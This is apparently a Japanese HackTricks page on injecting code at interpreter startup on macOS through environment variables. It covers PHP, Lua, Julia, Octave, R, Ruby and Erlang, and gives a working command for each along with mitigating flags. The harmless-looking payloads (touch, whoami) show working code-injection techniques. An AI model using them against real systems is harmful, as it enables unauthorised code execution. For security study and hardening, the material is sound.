# <span class="translation-source-anchor" id="macos-interpreter-startup-injection-via-environment-variables"></span>環境変数を介したmacOSインタープリターの起動時インジェクション

{{#include ../../../banners/hacktricks-training.md}}

これらのランタイム固有の手法では、継承された環境変数を使って起動時の設定を選択したり、コードを事前ロードしたり、意図されたワークロードの実行前にVMフラグを指定したりします。一部の手法ではファイルを使いますが、LuaとErlangではインラインコードの実行もサポートされています。

## <span class="translation-source-anchor" id="php-startup-configuration"></span>PHPの起動時設定

### <span class="translation-source-anchor" id="phprc--php_ini_scan_dir-and-auto_prepend_file"></span>`PHPRC` / `PHP_INI_SCAN_DIR` と `auto_prepend_file`

PHP CLIとCGIは、起動のたびに設定を読み込みます。`PHPRC`で攻撃者が読み取り可能な`php.ini`を指定できる一方、`PHP_INI_SCAN_DIR`では追加の`.ini`ファイルを検索するディレクトリを変更できます。`auto_prepend_file`ディレクティブを使うと、PHPは要求されたスクリプトより前にファイルを解析するため、この組み合わせによって起動時のコード実行が可能になります。<sup>[[1]](#references)[[2]](#references)</sup>

```bash
cat >/tmp/php-payload.php <<'PHP'
<?php file_put_contents('/tmp/php-prepend-executed', 'ok'); ?>
PHP
echo 'auto_prepend_file=/tmp/php-payload.php' >/tmp/attacker-php.ini

PHPRC=/tmp/attacker-php.ini php victim.php
```

別の方法として、`.ini`ファイルを含むディレクトリを指定できます。

```bash
mkdir -p /tmp/php-conf.d
echo 'auto_prepend_file=/tmp/php-payload.php' >/tmp/php-conf.d/99-prepend.ini
PHP_INI_SCAN_DIR=/tmp/php-conf.d php victim.php
```

`-n`オプションは`php.ini`を無視します。信頼できるパスを明示した`-c`は`PHPRC`より優先されます。長時間稼働するサーバーSAPIは通常、Webサーバーの起動時に設定を読み込む一方、CLIとCGIは起動のたびに読み込む点に注意してください。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lua-startup-code"></span>Luaの起動時コード

### `LUA_INIT`

コマンドラインオプションや対象スクリプトを処理する前に、スタンドアロンのLuaインタープリターは`LUA_INIT_<major>_<minor>`を実行します。バージョン付きの変数が存在しない場合は`LUA_INIT`を実行します。`@`で始まる値はファイルを指定します。それ以外の値はLuaコードとして直接評価されます。これにより、ファイルを使う方法と使わない方法の両方で起動時にコードを実行できます。<sup>[[3]](#references)</sup>

```bash
# File-backed
echo 'os.execute("touch /tmp/lua-init-executed")' >/tmp/lua-init.lua
LUA_INIT_5_4=@/tmp/lua-init.lua lua victim.lua

# Fileless
LUA_INIT='os.execute("touch /tmp/lua-inline-executed")' lua victim.lua
```

バージョン付きの名前はインタープリターによって異なります。たとえば`LUA_INIT_5_4`です。`lua -E`は、起動時コードやLuaモジュールのパスを含め、すべての環境変数を無視します。

## <span class="translation-source-anchor" id="julia-startup-depot"></span>Juliaの起動時デポ

### <span class="translation-source-anchor" id="julia_depot_path-and-startupjl"></span>`JULIA_DEPOT_PATH`と`startup.jl`

Juliaは通常、起動時に最初のデポにある`config/startup.jl`を実行します。`JULIA_DEPOT_PATH`はデポの一覧を制御するため、攻撃者が読み取り可能なツリーを指定すると、自動的に読み込まれる起動ファイルを別の場所に変更できます。<sup>[[4]](#references)[[5]](#references)</sup>

```bash
mkdir -p /tmp/julia-depot/config
echo 'run(`touch /tmp/julia-startup-executed`)' >/tmp/julia-depot/config/startup.jl

# A trailing empty entry expands to Julia's default depots.
JULIA_DEPOT_PATH=/tmp/julia-depot: julia victim.jl
```

末尾に区切り文字を付けると、被害者が通常のパッケージも引き続き利用できます。`julia --startup-file=no`はこの起動ファイルを無効にします。この変数はパッケージレジストリ、環境、キャッシュ、コードの読み込み場所も制御するため、起動前に消去してください。

## <span class="translation-source-anchor" id="gnu-octave-startup-files"></span>GNU Octaveの起動ファイル

### `OCTAVE_SITE_INITFILE` / `OCTAVE_VERSION_INITFILE`

GNU Octaveは、起動時にOctaveコマンドとして有効な複数のファイルを実行します。`OCTAVE_SITE_INITFILE`はサイト全体の起動ファイルを上書きし、`OCTAVE_VERSION_INITFILE`はバージョン固有の起動ファイルを上書きします。どちらの変数も、自動実行先を攻撃者が読み取り可能なファイルに変更できます。<sup>[[6]](#references)</sup>

```bash
cat >/tmp/octave-startup.m <<'OCTAVE'
system('touch /tmp/octave-startup-executed');
OCTAVE

OCTAVE_SITE_INITFILE=/tmp/octave-startup.m octave-cli --quiet victim.m
```

`--no-init-file`は`~/.octaverc`などのユーザーファイルをスキップするだけで、上記のサイトファイルの上書きは**停止しません**。サイトファイルを無効にするには`--no-site-file`を使い、すべての起動ファイルを無効にするには`--norc` / `-f`を使います。<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="r-startup-profiles-and-package-loading"></span>Rの起動プロファイルとパッケージの読み込み

### `R_PROFILE_USER` / `R_PROFILE`

起動時にRは、Rコードを含むサイトおよびユーザーのプロファイルファイルを読み込みます。`R_PROFILE`はサイトプロファイルを指定し、`R_PROFILE_USER`はユーザープロファイルを指定するため、継承された環境変数を使って、どちらの参照先も攻撃者が読み取り可能なファイルに変更できます。<sup>[[8]](#references)</sup>

```bash
echo 'file.create("/tmp/r-profile-executed")' >/tmp/attacker.Rprofile
R_PROFILE_USER=/tmp/attacker.Rprofile Rscript victim.R
```

`--no-init-file`はユーザープロファイルをスキップし、`--no-site-file`はサイトプロファイルをスキップします。`--vanilla`は両方の保護を適用します。Rはまず`R_ENVIRON`と`R_ENVIRON_USER`で指定された環境ファイルを処理しますが、これらのファイルで設定できるのは変数のみです。任意コードを直接実行できるのはプロファイル変数です。

### <span class="translation-source-anchor" id="r_default_packages--r_script_default_packages-and-library-paths"></span>`R_DEFAULT_PACKAGES` / `R_SCRIPT_DEFAULT_PACKAGES` とライブラリパス

R は起動時に、`R_DEFAULT_PACKAGES` で指定されたカンマ区切りのパッケージをアタッチします。`Rscript` では `R_SCRIPT_DEFAULT_PACKAGES` が優先されます。いずれかの環境変数を `R_LIBS`、`R_LIBS_USER`、または `R_LIBS_SITE` と組み合わせると、R が攻撃者の制御下にあるインストール済みパッケージを検索して読み込む可能性があります。そのパッケージの `.onLoad` または `.onAttach` フックは自動的に実行されます。<sup>[[8]](#references)[[9]](#references)</sup>

```bash
# Assume an installed package named htpayload exists below /tmp/r-library.
R_LIBS_USER=/tmp/r-library \
R_DEFAULT_PACKAGES=htpayload \
R --no-save --no-restore --silent

R_LIBS_USER=/tmp/r-library \
R_SCRIPT_DEFAULT_PACKAGES=htpayload \
Rscript victim.R
```

これには、単なる `.R` ファイルではなく、構造的に有効なインストール済み R パッケージが必要です。`--vanilla` では継承した環境変数が直接クリアされないため、信頼できるラッパーはプロファイルファイルを無効にするだけでなく、デフォルトパッケージとライブラリパスの環境変数も解除するか置き換える必要があります。

## <span class="translation-source-anchor" id="ruby-loader-options"></span>Ruby のローダーオプション

### RUBYOPT

Ruby はスクリプトを実行する前に、環境変数 `RUBYOPT` からサポート対象のコマンドラインスイッチを解析します。Ruby は `RUBYOPT` 内の `-e` によるコード実行を拒否しますが、`-I` でライブラリ検索ディレクトリを先頭に追加し、`-r` でライブラリを読み込ませることができます。攻撃者が制御する環境変数を使って Ruby を起動するプロセスは、攻撃者が制御する Ruby コードを読み込むように仕向けられる可能性があります。<sup>[[10]](#references)</sup>

`/tmp/inject.rb` を作成します。

```ruby:inject.rb
puts `whoami`
```

`hello.rb` などの無害な Ruby スクリプトを作成します。

```ruby:hello.rb
puts 'Hello, World!'
```

制御した `RUBYOPT` の値を指定して実行します。

```bash
RUBYOPT="-I/tmp -rinject" ruby hello.rb
```

この動作を無効にするには、スクリプト名の**前に** `--disable=rubyopt`（または `--disable-rubyopt`）を渡します。<sup>[[10]](#references)</sup>

```bash
RUBYOPT="-I/tmp -rinject" ruby --disable=rubyopt hello.rb
```

`hello.rb` の後に記述したオプションは、`ARGV` を通じてスクリプトに渡されます。Ruby による `RUBYOPT` の先行処理は無効になりません。<sup>[[10]](#references)</sup>

```bash
# This still loads /tmp/inject.rb because --disable-rubyopt is an argument to hello.rb.
RUBYOPT="-I/tmp -rinject" ruby hello.rb --disable-rubyopt
```

### RUBYLIB

`RUBYOPT` 内で `-I` を使って読み込みディレクトリを先頭に追加する代わりに、独立した環境変数 `RUBYLIB` を使うと、Ruby の `$LOAD_PATH` にディレクトリが追加されます。これを `RUBYOPT=-r<module>` と組み合わせると、`RUBYOPT` に `-I` を指定しなくても攻撃者のコードが読み込まれます。<sup>[[10]](#references)</sup>

```bash
echo "puts \`whoami\`" > /tmp/inject.rb
RUBYLIB=/tmp RUBYOPT=-rinject ruby hello.rb
```

## <span class="translation-source-anchor" id="erlang-and-elixir-vm-flags"></span>Erlang と Elixir の VM フラグ

### <span class="translation-source-anchor" id="erl_aflags-erl_flags-and-erl_zflags"></span>`ERL_AFLAGS`、`ERL_FLAGS`、および `ERL_ZFLAGS`

`erl` ランチャーは、コマンドラインの先頭に `ERL_AFLAGS` を追加し、末尾に `ERL_FLAGS` / `ERL_ZFLAGS` を追加します。`-eval` は VM の初期化中に Erlang 式を評価するため、これらの環境変数を使えば、意図した処理が始まる前にファイルを使わずコードを実行できます。<sup>[[11]](#references)</sup>

```bash
ERL_AFLAGS="-noshell -eval 'file:write_file(\"/tmp/erl-aflags-executed\", <<\"ok\">>).' -s init stop" erl
```

Elixir、Mix、Phoenix、および多くの Elixir リリースは、最終的に Erlang VM を起動するため、これらのフラグを継承することがあります。使用するリリースラッパーの挙動を確認してください。VM 引数を再構成したりサニタイズしたりする場合がある一方、一部のツールは `ERL_AFLAGS`、`ERL_ZFLAGS`、または `ELIXIR_ERL_OPTIONS` を明示的にサポートしています。<sup>[[12]](#references)</sup>

ファイルを必要とする手法の多くとは異なり、`-eval` のペイロードには攻撃者が制御するファイルは不要です。信頼できるラッパーはランタイムを起動する前に、3つすべての Erlang フラグ環境変数（Elixir の場合は `ELIXIR_ERL_OPTIONS` も）をクリアする必要があります。パーサーと引数の順序を完全に理解していない限り、個々の VM フラグを許可リストで制限しようとしないでください。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [PHP 設定ファイル](https://www.php.net/manual/en/configuration.file.php)
- [2] [PHP の `auto_prepend_file`](https://www.php.net/manual/en/ini.core.php#ini.auto-prepend-file)
- [3] [Lua 5.4 スタンドアロンインタープリター](https://www.lua.org/manual/5.4/manual.html#7)
- [4] [Juliaコマンドラインインターフェース：起動ファイル](https://docs.julialang.org/en/v1/manual/command-line-interface/#Startup-file)
- [5] [Julia環境変数：`JULIA_DEPOT_PATH`](https://docs.julialang.org/en/v1/manual/environment-variables/#JULIA_DEPOT_PATH)
- [6] [GNU Octaveの起動ファイル](https://docs.octave.org/latest/Startup-Files.html)
- [7] [GNU Octaveのコマンドラインオプション](https://docs.octave.org/latest/Command-Line-Options.html)
- [8] [Rセッション開始時の初期化](https://stat.ethz.ch/R-manual/R-devel/library/base/html/Startup.html)
- [9] [Rのインストールと管理：アドオンパッケージ](https://stat.ethz.ch/CRAN/doc/manuals/r-release/R-admin.html)
- [10] [Rubyドキュメント - Rubyコマンドラインオプション](https://ruby-doc.org/3.4/ruby/options_md.html)
- [11] [`erl`コマンドと環境変数](https://www.erlang.org/doc/apps/erts/erl_cmd.html)
- [12] [ElixirリリースとVM環境オプション](https://hexdocs.pm/elixir/releases.html#operating-system-scripts)

{{#include ../../../banners/hacktricks-training.md}}
